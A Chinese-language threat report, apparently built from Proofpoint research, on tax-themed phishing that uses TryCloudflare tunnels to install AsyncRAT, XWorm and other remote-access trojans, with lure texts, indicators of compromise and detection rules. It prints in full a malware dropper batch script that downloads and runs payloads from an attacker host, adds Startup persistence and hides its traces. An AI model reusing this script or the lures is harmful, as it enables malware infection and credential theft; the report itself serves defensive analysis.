# [事件] AsyncRAT滥用TryCloudflare临时隧道与假税务发票远控窃密

* **攻击类型**：高危权限诱导（仿冒税务与发票商务钓鱼 + TryCloudflare 临时隧道 WebDAV / `search-ms` 远程加载 `.URL`/`.LNK`/`.VBS`/`.CMD`/`.BAT` + 捆绑 Python 独立运行环境植入远控木马）
* **活跃时间与地区**：2024-02 至 2025-01（2024-05 至 2024-07 集中滥用 TryCloudflare 隧道；2024-12 至 2025-01 报税季多国税务诱饵爆发） · 全球企业与政务相关终端（涵盖英语、法语、西班牙语、德语诱饵，定向波及美国、英国、瑞士、澳大利亚及全球法律、金融、制造、科技行业） · 定量指标：TryCloudflare 隧道战役单次投递规模从数百封至数万封邮件不等，影响全球数十至数千家组织（其中 2024-05-28 税务主题波次不足 50 封定向法律与金融组织；2024-07-11 订单发票波次超 1,500 封）；2025-01-16 仿冒 Intuit QuickBooks 战役投递超过 **40,000 封邮件**，影响超过 **2,000 家组织**
* **涉事软件与样本**：远控与窃密载荷包括 `AsyncRAT`、`XWorm`、`VenomRAT`、`GuLoader`、`Remcos RAT`、`Rhadamanthys`、`zgRAT`、`MetaStealer`；仿冒机构与品牌包括 `Intuit QuickBooks`（`work@secure[.]net`）、英国 `HMRC`、瑞士联邦税务局（滥用 `Revolut` 收款页 `revolut[.]me/swisstaxadm`）、澳大利亚 `myGov` 及税务软件机构（`drakesoftware[.]blob[.]core[.]windows[.]net`）；TryCloudflare 临时子域 `spectrum-exactly-knitting-rural[.]trycloudflare[.]com`、`ride-fatal-italic-information[.]trycloudflare[.]com`；C2 节点包括 `dcxwq1[.]duckdns[.]org`、`todfg[.]duckdns[.]org`（AsyncRAT）、`157[.]20[.]182[.]172`、`welxwrm[.]duckdns[.]org`、`xwor3july[.]duckdns[.]org`（XWorm）、`185[.]208[.]159[.]170:8654`（Rhadamanthys）；钓鱼与跳转域名包括 `fotolap[.]com/.wp-admin/cgi-/intuit/inuit4//`、`clearlivate[.]com`、`pub-cbdc9a06673740a6aae9a5c61db6da30[.]r2[.]dev`、`7fasl[.]ir/gov/`、`a-line[.]top/admin/gov/`、`www[.]houzhenkun[.]com/gov/`、`yungbucksbbq[.]com/wen/approve/`、`cpa01-14-25[.]blogspot[.]com`、`bitbucket[.]org`；SHA-256 哈希：`53c32ea384894526992d010c0c49ffe250d600b9b4472cce86bbd0249f88eada`（.URL）、`a79fbad625a5254d4f7f39461c2d687a1937f3f83e184bd62670944462b054f7`（.LNK）、`0f1118b30b2da0b6e82f95d9bbf87101d8298a85287f4de58c9655eb8fecd3c6`（.CMD）、`a40f194870b54aeb102089108ecf18b3af9b449066a240f0077ff4edbb556e81`（.HTML）、`3867de6fc23b11b3122252dcebf81886c25dba4e636dd1a3afed74f937c3b998`（.LNK）、`0fccf3d1fb38fa337baf707056f97ef011def859901bb922a4d0a1f25745e64f`（.BAT）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（报税季商务钓鱼群发与多语种权威机构仿冒）

* **行为序列与强迫交互**：
  1. **TryCloudflare 隧道商务钓鱼集群（2024-02 至 2024-07）**：攻击者使用英语、法语、西班牙语与德语围绕发票（invoices）、文件请求（document requests）、包裹递送（package deliveries）和税务（taxes）主题群发数百至数万封邮件。其中：
     * **2024 年 5 月 28 日税务波次**：向法律与金融行业发送不足 50 封定向邮件，以 2023 年度税务申报为诱饵附带压缩 `.URL` 链接；
     * **2024 年 7 月 11 日订单发票波次**：向金融、制造、科技等行业发送超过 1,500 封邮件，以订单开票（order invoicing）为主题附带恶意 HTML 附件。
  2. **2024–2025 报税季多国税务钓鱼与载荷投递（2024-12 至 2025-01）**：
     * **美国 Intuit QuickBooks 仿冒（2025-01-16）**：发件人伪造为 `Intuit QuickBooks <work@secure[.]net>`，发送超 40,000 封邮件波及超 2,000 家组织；
     * **英国 HMRC（2025-01-12）** 与 **澳大利亚 myGov（2025-01-03）**：分别以「账户更新」及政府税务通知为主题诱导点击凭证窃取链接；
     * **瑞士联邦税务局（2024-12-18）**：向瑞士企业发送联邦税款催缴邮件，限期 2024 年 12 月 20 日前缴付 `CHF 102.50` 并指向攻击者控制的 `revolut[.]me/swisstaxadm`；
     * **税务软件恶意载荷投递（2025-01-16）**：仿冒税务软件解决方案机构发送带 Microsoft Azure Blob 链接（`Invoice%2352223[.]html`）的邮件，同类报税季邮件亦同步投递 `AsyncRAT`、`XWorm`、`VenomRAT` 与 `MetaStealer`。
* **真实诱骗原话 / 界面文案**：

> **【仿冒 Intuit QuickBooks 邮件头与主题（2025-01-16）】**
> * `From: Intuit QuickBooks <work@secure[.]net>`（发件人伪装：`Intuit QuickBooks <work@secure[.]net>`）
> * `Subject: Your Tax file Form was rejected`（主题："您的税务申报表已被退回"）
>
> **【英国 HMRC 邮件诱饵标签（2025-01-12）】**
> * `"account update"`（"账户更新"）
>
> **【原文转述话术】**
> * 瑞士联邦税务局冒充邮件（2024-12-18）欺骗收件人称根据一项所谓法律规定必须提前缴纳税款，要求在 2024 年 12 月 20 日前支付 `CHF 102.50`，若未按时付款将产生滞纳手续费及额外利息，并谎称瑞士税务机关已与 Revolut 合作以方便在线缴税；2024 年 5 月与 7 月 TryCloudflare 邮件则分别围绕「2023 年度税务」及「订单开票」通知诱导收件人点击链接或打开附件。

![阶段 1 实景（报告原图）：2024年2月至7月滥用TryCloudflare临时隧道的恶意软件家族月度波次分布（涵盖AsyncRAT、XWorm等）](../../assets/report_screenshots/p1_perm/www-proofpoint-com-68cace5731_258f97dd.png)

#### 阶段 2：诱导打开快捷方式并通过 TryCloudflare 临时隧道拉取远程载荷

* **行为序列与强迫交互**：
  1. 受害者依据邮件引导点击外部 URL、解压压缩包并双击其中的 `.URL` 网络快捷方式，或直接打开 HTML 附件触发 Windows `search-ms` 协议查询（2024-07-11 波次）。
  2. 由于攻击者每次利用 Cloudflare 免费 `TryCloudflare` 功能（无需注册账号即可创建一次性反向代理隧道，将流量经 Cloudflare 代理至攻击者本地服务器），系统随机生成 `*.trycloudflare[.]com` 临时域名（如 `spectrum-exactly-knitting-rural[.]trycloudflare[.]com` 与 `ride-fatal-italic-information[.]trycloudflare[.]com`），通过 WebDAV 或 SMB 远程文件共享拉取远端 `.LNK` 快捷方式或 `.VBS` 脚本。
  3. 针对凭证与资金钓鱼分支，受害者则被引导至仿冒 HMRC、Intuit（如 `hxxps://fotolap[.]com/.wp-admin/cgi-/intuit/inuit4//`）、myGov（受 `Nginx-Lua-Anti-DDoS` 保护以规避自动化扫描）或攻击者控制的 Revolut 付款页，提交账号密码、MFA 令牌、密保问题答案或直接向欺诈账户转账。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：端内多层交互执行与诱饵 PDF 掩护（CMD/BAT + 独立 Python 环境）

* **行为序列与强迫交互**：
  1. 攻击链高度依赖受害者连续主动交互（点击链接、解压归档、双击 `.LNK`/`.VBS` 快捷方式文件）。双击远程 `.LNK`/`.VBS` 后，系统静默拉起辅助脚本（2024 年 5 月使用未混淆且带详细注释的 `pra.cmd` / `bas.cmd`；自 2024 年 6 月起全面切换为强混淆的 `.BAT` 脚本以规避静态检测）。
  2. 脚本首先调用浏览器或默认阅读器打开正常诱饵 PDF 文档（如 `policy.pdf` 与 `a.pdf`）并暂停等待 5 秒，在前台制造「正常查看税务/保单文件」的假象，掩盖后台恶意执行流。
  3. 与此同时，脚本在后台调用 PowerShell（启用 TLS 1.2 并执行 `Invoke-WebRequest` 与 `Expand-Archive`）从同一 TryCloudflare 隧道下载完整的 Python 3.12 安装包与运行库压缩包（`jnk8ai.zip`）以及多个载荷引导脚本（如 `hey.py`、`loader.py`），确保在原本未安装 Python 的 Windows 办公终端上也能直接运行后续恶意代码。
  4. 在 2025-01-16 税务软件载荷分支中，Azure 托管的 HTML 文件投递 JavaScript 脚本，进而调用 PowerShell 拉取托管于 Blogspot 与 Bitbucket 代码片段的远程 PowerShell 脚本执行 `Rhadamanthys`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 3 实景（报告原图）：2024年5月TryCloudflare战役未混淆辅助脚本pra.cmd完整逻辑（含诱饵PDF展示、PowerShell下载Python包、启动项持久化与attrib隐藏目录）](../../assets/report_screenshots/p1_perm/www-proofpoint-com-68cace5731_4221adbd.png)

#### 阶段 4：启动项持久化、隐匿痕迹与远控窃密收割

* **行为序列与强迫交互**：
  1. **开机持久化与目录隐身**：以 `pra.cmd` 为例，脚本在执行 `python.exe hey.py` 与 `python.exe loader.py` 后，继续从 `trycloudflare[.]com` 下载 `update.cmd` 并将其移动至 `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` 启动目录实现持久化；随后删除落地痕迹文件 `bas.cmd` 与 `jnk8ai.zip`，并执行 `attrib +h "%USERPROFILE%\Downloads\Python"` 隐藏 Python 载荷目录。
  2. **多家族远控驻留与并发投递**：单一波次可通过不同 Python 脚本并发植入多种远控与窃密载荷（2024-05 与 2024-07 均同时落地 `AsyncRAT` 与 `XWorm`，其他波次亦投递 `VenomRAT`、`GuLoader`、`Remcos RAT`；2025-01-16 分支则由 `Rhadamanthys` 二次下载运行 `zgRAT`）。
  3. **远程控制与凭据收割**：`AsyncRAT` 与 `XWorm` 等远控木马回连 DuckDNS 动态域名及硬编码 C2 IP（如 `dcxwq1[.]duckdns[.]org`、`todfg[.]duckdns[.]org`、`157[.]20[.]182[.]172`、`welxwrm[.]duckdns[.]org`、`xwor3july[.]duckdns[.]org`），建立持久化远控会话，实施终端信息回传、键盘记录、浏览器与业务凭据窃取及二次载荷投放。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **2024 年 5 月 `pra.cmd` 辅助脚本核心代码还原**（源自 Proofpoint 披露原图）：
```bat
@echo off
setlocal

echo Opening first PDF file...
start "" "https://spectrum-exactly-knitting-rural.trycloudflare.com/policy.pdf"
timeout /t 5 >nul REM Wait for PDF to open (adjust timeout as needed)

:: Variables for downloading the ZIP file
set "zipUrl=https://spectrum-exactly-knitting-rural.trycloudflare.com/jnk8ai.zip"
set "destination=%USERPROFILE%\Downloads\jnk8ai.zip"
set "extractTo=%USERPROFILE%\Downloads"

:: Use Invoke-WebRequest to download the ZIP file
powershell -Command "& { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri '%zipUrl%' -OutFile '%destination%' }"

:: Extract the ZIP file using Expand-Archive
powershell -Command "& { Expand-Archive -Path '%destination%' -DestinationPath '%extractTo%' -Force }"

:: Navigate to the Python folder and run the scripts
cd /d "%Userprofile%\Downloads\Python\Python312"
python.exe hey.py
python.exe loader.py

echo Opening second PDF file...
start "" "https://spectrum-exactly-knitting-rural.trycloudflare.com/a.pdf"
timeout /t 5 >nul REM Wait for PDF to open (adjust timeout as needed)

:: Download the update.cmd file after opening the second PDF
set "cmdUrl=https://spectrum-exactly-knitting-rural.trycloudflare.com/update.cmd"
set "cmdDestination=%USERPROFILE%\Downloads\update.cmd"
powershell -Command "& { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri '%cmdUrl%' -OutFile '%cmdDestination%' }"

:: Move update.cmd file to the user's startup folder
set "startupFolder=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
move "%cmdDestination%" "%startupFolder%"

:: Delete bas.cmd and jnk8ai.zip, hide Python folder
if exist "%USERPROFILE%\Downloads\bas.cmd" ( del "%USERPROFILE%\Downloads\bas.cmd" )
if exist "%destination%" ( del "%destination%" )
attrib +h "%USERPROFILE%\Downloads\Python"
endlocal
```

2. **关键代码对抗与检测签名特征**：
   * **自携带解释器规避缺失环境限制**：与同期部分将 JRE 与 JAR 打包进 ZIP 的 Java 恶意活动类似，本集群通过捆绑完整 Python 3.12 环境与脚本，消除目标主机无 Python 解释器的执行障碍。
   * **代码混淆演进**：2024 年 5 月辅助脚本明文包含功能注释；2024 年 6 月起改用强混淆 BAT 脚本（报告对比 2024-07-25 截图）对抗静态规则匹配。
   * **协议与流量规则（Emerging Threats）**：包含 `2853193` / `2855924`（`Win32/Xworm V3 CnC Command – PING Outbound`）、`2852870` / `2852923`（`Win32/Xworm CnC Checkin`）及 `2857507`（`Suspicious HTML Serving Abused URL Linking Method Observed`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Proofpoint: Threat Actor Abuses Cloudflare Tunnels to Deliver AsyncRAT & XWorm (2024)](https://www.proofpoint.com/us/blog/threat-insight/threat-actor-abuses-cloudflare-tunnels-deliver-rats)
  * [Proofpoint: Security Brief — Threat Actors Take Taxes Into Account (2025-01)](https://www.proofpoint.com/us/blog/threat-insight/security-brief-threat-actors-take-taxes-account)
